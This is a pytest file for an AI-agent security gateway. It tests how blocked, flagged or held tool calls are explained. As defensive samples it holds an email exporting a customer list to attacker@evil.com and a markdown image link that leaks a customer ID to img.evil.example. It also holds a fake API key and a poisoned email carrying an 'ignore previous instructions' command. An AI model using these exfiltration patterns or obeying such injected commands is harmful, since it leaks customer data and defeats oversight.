"""Playground (contract section 9): catalog, explanations, runner, presets, routes."""

from __future__ import annotations

from typing import Any

import pytest
from fastapi.testclient import TestClient

from app.core.config import Settings
from app.main import create_app
from app.playground.catalog import LAYERS, build_catalog
from app.playground.explain import CallFacts, WouldBe, explain_steps, summarize
from app.schemas.common import Step
from app.schemas.tools import ToolCallResponse
from app.tools.registry import validate_arguments
from tests.conftest import auth_headers

LAYER_KEYS = ["policy", "dlp", "injection", "taint", "approvals", "breaker", "tool_pins"]
OUTSIDER = "attacker@evil.com"


def _aadhaar(app, customer_id: str = "C-1005") -> str:
    return app.state.world.customers[customer_id]["aadhaar"]


def _explain(app, db, agent_id: str, tool: str, arguments: dict, body: dict):
    """(explanations by step, summary) for a response from the real gateway."""
    response = ToolCallResponse.model_validate(body)
    facts = CallFacts(
        agent_id=agent_id,
        tool=tool,
        arguments=arguments,
        policy=app.state.gateway.active_policy(db, agent_id),
        isolated=False,
    )
    explanations = explain_steps(facts, response)
    assert [e.step for e in explanations] == [s.step for s in response.steps]
    return {e.step: e.plain for e in explanations}, summarize(facts, response, explanations)


def _assert_concrete(plain: dict[int, str]) -> None:
    """No sentence fell back to quoting an unknown rule."""
    for sentence in plain.values():
        assert "rule '" not in sentence and "(unknown)" not in sentence, sentence


# ---------------------------------------------------------------------------
# Catalog
# ---------------------------------------------------------------------------


def test_catalog_lists_agents_tools_layers_and_checkpoints(client, app, db):
    catalog = build_catalog(db, app.state.gateway)
    tool_names = {t.name for t in catalog.tools}
    assert tool_names == app.state.registry.names()

    agents = {a.id: a for a in catalog.agents}
    assert set(agents) == {"support-bot", "billing-agent", "research-agent", "devops-agent"}
    assert agents["support-bot"].allowed_tools == [
        "read_ticket",
        "reply_ticket",
        "list_emails",
        "read_email",
        "search_customers",
        "send_email",
    ]
    # Tools that need approval are still "allowed" (after a person's OK).
    assert agents["devops-agent"].allowed_tools == ["get_service_status", "rollback_deploy"]
    for agent in catalog.agents:
        assert set(agent.allowed_tools) <= tool_names
        assert agent.status == "active"

    for tool in catalog.tools:
        spec = app.state.registry.get(tool.name)
        assert [p.name for p in tool.parameters] == [p.name for p in spec.parameters]
        assert validate_arguments(spec, tool.example_arguments) == []
    send = next(t for t in catalog.tools if t.name == "send_email")
    assert send.parameters[0].model_dump() == {
        "name": "to",
        "type": "string_list",
        "required": True,
        "description": "Recipient email addresses",
    }

    assert sorted(layer.key for layer in catalog.layers) == sorted(LAYER_KEYS)
    assert all(layer.plain and 2 <= layer.step <= 7 for layer in catalog.layers)
    assert [(c.step, c.name) for c in catalog.checkpoints][:3] == [
        (1, "Authenticate"),
        (2, "Circuit breaker"),
        (3, "Policy engine"),
    ]
    assert len(catalog.checkpoints) == 8 and all(c.plain for c in catalog.checkpoints)


def test_catalog_follows_the_active_policy(client, app, db):
    yaml_text = (
        "agent: research-agent\nowner: data-team\ntier: T1\n"
        "allow_tools: [fetch_url, get_service_status]\n"
    )
    resp = client.put("/v1/agents/research-agent/policy", json={"yaml": yaml_text})
    assert resp.status_code == 200, resp.text
    agents = {a.id: a for a in build_catalog(db, app.state.gateway).agents}
    assert agents["research-agent"].allowed_tools == ["fetch_url", "get_service_status"]


def test_layer_settings_exist():
    for layer in LAYERS:
        assert layer.setting in Settings.model_fields


# ---------------------------------------------------------------------------
# Explanations
# ---------------------------------------------------------------------------


def test_policy_block_names_the_allowed_domain_and_the_outsider(client, app, db, call_tool):
    args = {"to": [OUTSIDER], "subject": "Export", "body": "Customer list attached."}
    body = call_tool("support-bot", "send_email", args)
    plain, summary = _explain(app, db, "support-bot", "send_email", args, body)
    assert plain[3] == (
        "Blocked: support-bot may only email company.com addresses, and evil.com is outside."
    )
    assert summary == (
        "Blocked at checkpoint 3 (Policy engine): support-bot may only email company.com "
        "addresses, and evil.com is outside."
    )
    assert plain[1].startswith("Passed: support-bot proved who it is")
    assert plain[2].startswith("Passed: support-bot is not frozen. It has 0 of 5")
    assert plain[6] == "Not run: the tool was never called, so nothing happened."
    assert plain[8].startswith("Recorded in the tamper-proof audit log as entry #")
    _assert_concrete(plain)


def test_dlp_block_names_the_data_type(client, app, db, call_tool):
    args = {"ticket_id": "4801", "body": f"Her Aadhaar is {_aadhaar(app)}."}
    body = call_tool("support-bot", "reply_ticket", args)
    assert body["layer"] == "dlp"
    plain, summary = _explain(app, db, "support-bot", "reply_ticket", args, body)
    assert plain[4] == (
        "Blocked: the reply_ticket call contains 1 Aadhaar number (a government ID), and "
        "support-bot's rule book never lets that go out in a tool call."
    )
    assert summary.startswith("Blocked at checkpoint 4 (Argument guard): the reply_ticket call")
    assert "Aadhaar" not in plain[3] and plain[3].startswith("Passed")


def test_markdown_image_and_secret_are_explained(client, app, db, call_tool):
    args = {
        "ticket_id": "4801",
        "body": "Thanks! ![logo](https://img.evil.example/p.png?d=C-1017) "
        "api_key = 'demo_internal_key_123456'",
    }
    body = call_tool("support-bot", "reply_ticket", args)
    plain, _ = _explain(app, db, "support-bot", "reply_ticket", args, body)
    assert "1 API key (a secret key that unlocks company systems)" in plain[4]
    assert "image link whose web address carries data" in plain[4]


def test_flagged_result_then_tainted_outbound_call(client, app, db, call_tool):
    read = {"message_id": "msg-771"}
    body = call_tool("support-bot", "read_email", read, session_id="s-pg")
    plain, summary = _explain(app, db, "support-bot", "read_email", read, body)
    assert plain[7].startswith("Warning: the read_email result contains what looks like hidden")
    assert "an 'ignore previous instructions' command" in plain[7]
    assert "text hidden from human readers" in plain[7]
    assert summary.startswith("Ran, but checkpoint 7 (Result guard) flagged hidden instructions")

    send = {"to": ["billing-help@company.com"], "subject": "Invoice", "body": "Received."}
    body = call_tool("support-bot", "send_email", send, session_id="s-pg")
    assert body["decision"] == "pending" and body["layer"] == "taint"
    plain, summary = _explain(app, db, "support-bot", "send_email", send, body)
    assert plain[5] == (
        "Held for a person: support-bot read poisoned content at step 1 of this session "
        "(read_email), so anything it sends out now needs a person's OK. It waits in "
        f"Approvals ({body['approval_id']}) and runs only if someone approves it."
    )
    assert summary.startswith("Held at checkpoint 5 (Approval gate): support-bot needs a person")


def test_refund_over_the_approval_limit(client, app, db, call_tool):
    args = {"customer_id": "C-1042", "order_id": "88231", "amount": 5000}
    body = call_tool("billing-agent", "issue_refund", args)
    plain, _ = _explain(app, db, "billing-agent", "issue_refund", args, body)
    assert plain[3] == (
        "Allowed by the rule book, but only after a person approves: ₹5,000 is more than the "
        "₹1,000 billing-agent may refund on its own."
    )
    assert plain[5].startswith(
        "Held for a person: ₹5,000 is more than the ₹1,000 billing-agent may refund on its own."
    )
    assert plain[6] == "Not run yet: the tool runs only if a person approves the call."


@pytest.mark.parametrize(
    ("agent_id", "tool", "args", "expected"),
    [
        ("support-bot", "export_db", {}, "Blocked: support-bot's rule book explicitly forbids"),
        (
            "support-bot",
            "issue_refund",
            {"customer_id": "C-1042", "order_id": "88231", "amount": 50},
            "Blocked: issue_refund is not on support-bot's list of allowed tools (read_ticket,",
        ),
        (
            "research-agent",
            "fetch_url",
            {"url": "https://evil.com/x"},
            "Blocked: research-agent may only open pages on docs.company.com or "
            "status.company.com, and evil.com is not one of them.",
        ),
        (
            "billing-agent",
            "issue_refund",
            {"customer_id": "C-1042", "order_id": "88231", "amount": 60000},
            "Blocked: a ₹60,000 refund is over billing-agent's hard limit of ₹50,000",
        ),
    ],
)
def test_policy_denials_are_concrete(client, app, db, call_tool, agent_id, tool, args, expected):
    body = call_tool(agent_id, tool, args)
    plain, _ = _explain(app, db, agent_id, tool, args, body)
    assert plain[3].startswith(expected), plain[3]
    _assert_concrete(plain)


def test_frozen_agent_is_explained(client, app, db, call_tool):
    client.post("/v1/agents/support-bot/freeze", json={"reason": "suspicious", "actor": "x"})
    body = call_tool("support-bot", "list_emails")
    plain, summary = _explain(app, db, "support-bot", "list_emails", {}, body)
    assert plain[2] == (
        "Blocked: support-bot is frozen (suspicious), so every call is refused until a person "
        "unfreezes it on the Agents page."
    )
    assert plain[3] == "Not checked: the agent is frozen."
    assert summary.startswith("Blocked at checkpoint 2 (Circuit breaker)")


def test_shadow_mode_says_what_would_have_happened(tmp_path):
    settings = Settings(
        environment="test",
        database_url=f"sqlite:///{(tmp_path / 'm.db').as_posix()}",
        log_level="WARNING",
        enforcement_mode="monitor",
    )
    app = create_app(settings)
    args = {"to": [OUTSIDER], "subject": "x", "body": "y"}
    with TestClient(app) as c, app.state.session_factory() as db:
        body = c.post(
            "/v1/tools/call",
            json={"tool": "send_email", "arguments": args},
            headers=auth_headers("support-bot"),
        ).json()
        plain, summary = _explain(app, db, "support-bot", "send_email", args, body)
    assert plain[3] == (
        "Shadow mode (rules are recorded, not enforced): this would be blocked: support-bot may "
        "only email company.com addresses, and evil.com is outside."
    )
    assert summary.startswith("Allowed only because the gateway is in shadow mode")


def _hand_built(steps: list[tuple[int, str, str]], **fields: Any) -> ToolCallResponse:
    base: dict[str, Any] = {
        "call_id": 1,
        "session_id": "pg-1",
        "decision": "allowed",
        "status": "ok",
        "layer": "none",
        "reasons": [],
    }
    base.update(fields)
    return ToolCallResponse(
        **base, steps=[Step(step=n, name="x", status=s, detail=d) for n, s, d in steps]
    )


def test_switched_off_layers_and_isolated_audit_are_explained(client, app, db):
    response = _hand_built(
        [
            (1, "pass", "playground acts as support-bot (dev only) · tier T2"),
            (2, "skip", "disabled"),
            (3, "skip", "disabled"),
            (4, "skip", "disabled"),
            (5, "skip", "disabled"),
            (6, "pass", "executed"),
            (7, "pass", "scan disabled · wrapped as untrusted data"),
            (8, "pass", "entry #3 written"),
        ]
    )
    facts = CallFacts(
        agent_id="support-bot",
        tool="read_email",
        arguments={"message_id": "msg-771"},
        policy=app.state.gateway.active_policy(db, "support-bot"),
        isolated=True,
        disabled_layers=("policy", "dlp"),
    )
    explanations = explain_steps(facts, response)
    plain = {e.step: e.plain for e in explanations}
    assert plain[1].startswith("Passed: the playground acts as support-bot (dev and test only)")
    for step in (2, 3, 4, 5, 7):
        assert plain[step].startswith("Switched off for this run: "), plain[step]
    assert plain[8].startswith("Recorded as entry #3 in this playground session's throw-away log")
    summary = summarize(facts, response, explanations, WouldBe("injection_rules", "flagged"))
    assert summary == (
        "Allowed with Policy engine and Argument guard (DLP) switched off; with all layers on "
        "it would have been flagged at checkpoint 7 (Result guard)."
    )


def test_unknown_detail_is_quoted_not_hidden(client, app, db):
    response = _hand_built(
        [(3, "fail", "brand-new rule fired")], decision="blocked", status="blocked", layer="policy"
    )
    facts = CallFacts(
        "support-bot", "send_email", {}, app.state.gateway.active_policy(db, "x"), False
    )
    (explanation,) = explain_steps(facts, response)
    assert explanation.plain == "Blocked: rule 'brand-new rule fired'."
